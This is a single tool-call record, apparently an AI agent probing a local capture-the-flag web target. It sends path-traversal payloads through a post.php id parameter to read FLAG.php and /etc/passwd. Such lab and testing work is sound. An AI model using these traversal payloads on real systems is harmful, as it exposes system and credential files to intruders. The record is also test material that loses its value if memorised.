# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":600,"max-requests":10,"regexp-match":"Post not found|root:|FLAG\\{|\\w+\\{","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["..//FLAG.php","..//../FLAG.php","..//..//FLAG.php","..//..//..//FLAG.php","../..//FLAG.php","..//etc/passwd","..//../etc/passwd","..//..//etc/passwd","..//FLAG","..//..//FLAG"]}},"identifier":"lfi_double_traversal_absolute"}
```

